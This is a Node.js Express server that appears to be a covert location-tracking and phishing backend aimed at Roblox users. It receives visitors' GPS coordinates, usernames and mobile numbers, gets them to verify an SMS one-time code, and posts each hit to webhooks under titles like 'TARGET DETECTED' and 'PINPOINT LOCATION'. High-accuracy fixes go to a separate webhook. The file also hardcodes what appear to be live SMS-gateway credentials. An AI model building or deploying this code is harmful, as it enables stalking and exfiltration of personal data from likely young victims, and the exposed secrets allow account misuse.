const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER (Supports Dual Sending) ---
async function sendWebhook(title, color, fields, accuracy = 100) {
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "R$ Tracker System" }, timestamp: new Date()
  };

  // 1. PRIMARY WEBHOOK (Sab kuch bhejega)
  if (process.env.WEBHOOK_URL) {
      try {
        await fetch(process.env.WEBHOOK_URL, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [embed] })
        });
      } catch (err) { console.error("Main Webhook Error"); }
  }

  // 2. SECONDARY WEBHOOK (Sirf High Accuracy < 10m)
  // Render Environment Variables mein 'WEBHOOK_URL_2' set karna padega
  if (process.env.WEBHOOK_URL_2 && accuracy < 10) {
      const highAccEmbed = { ...embed, title: "🎯 PINPOINT LOCATION (<10m)", color: 3066993 }; // Green Color
      try {
        await fetch(process.env.WEBHOOK_URL_2, {
          method: "POST", headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [highAccEmbed] })
        });
        console.log("High Accuracy Hit Sent to Webhook 2");
      } catch (err) { console.error("Webhook 2 Error"); }
  }
}

// --- LOCATION ROUTE (Smart Dual Send) ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName, accuracy, type } = req.body;
  const mapLink = `https://www.google.com/maps?q=$${lat},${lon}`;
  
  let statusTitle = "📍 TARGET DETECTED";
  let color = 16776960; // Yellow

  if(type === "PRECISION_UPDATE") {
      statusTitle = "📡 SIGNAL LOCKED (High Accuracy)";
      color = 3447003; // Blue
  } else if(type === "FINAL_REPORT") {
      statusTitle = "🏁 SESSION CLOSED";
      color = 15158332; // Red
  }

  // Pass accuracy to the helper so it knows whether to use Webhook 2
  await sendWebhook(statusTitle, color, [
    { name: "👤 Identity", value: `**User:** ${username}\n**Name:** ${displayName}`, inline: true },
    { name: "📡 Info", value: `**Acc:** ${Math.round(accuracy)}m\n**Type:** ${type}`, inline: true },
    { name: "🌍 Coordinates", value: `${lat}, ${lon}`, inline: false },
    { name: "🔗 Map", value: `[Open Google Maps](${mapLink})`, inline: false }
  ], accuracy);

  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();
    
    let friendsCount = "Hidden";
    try {
        const friendsResp = await fetch(`https://friends.roblox.com/v1/users/${userId}/friends/count`);
        const fData = await friendsResp.json();
        friendsCount = fData.count;
    } catch(e) {}

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, created: userData.created, friends: friendsCount,
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- OTP SEND ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  try {
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      const smsResp = await fetch(sendUrl, { method: "POST", headers: { "authToken": MC_AUTH_TOKEN } });
      const smsData = await smsResp.json();

      if(smsData.responseCode === 200) {
          sessions[mobile] = { verificationId: smsData.data.verificationId, username, displayName };
          await sendWebhook("📱 OTP SENT", 16776960, [
            { name: "User", value: username, inline: true },
            { name: "Mobile", value: `+91 ${mobile}`, inline: true }
          ]);
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "Gateway Error" });
      }
  } catch (e) { res.status(500).json({ success: false, message: "Server Error" }); }
});

// --- OTP VERIFY ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];
  if (!session) return res.status(400).json({ success: false, message: "Expired" });

  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validateOtp?countryCode=91&mobileNumber=${mobile}&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          const verifyResp = await fetch(verifyUrl, { method: "GET", headers: { "authToken": MC_AUTH_TOKEN, "Content-Type": "application/json" } });
          const verifyData = await verifyResp.json();

          if (verifyData.responseCode === 200 && (verifyData.data?.verificationStatus === "VERIFIED" || verifyData.data?.verificationStatus === "VERIFICATION_COMPLETED")) {
               await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
                   { name: "User", value: session.username, inline: true },
                   { name: "Mobile", value: mobile, inline: true },
                   { name: "Status", value: "Verified", inline: false }
               ]);
               if(sessions[mobile]) delete sessions[mobile];
               return res.json({ success: true });
          }
      } catch (e) {}
  }
  res.status(400).json({ success: false, message: "Invalid OTP" });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
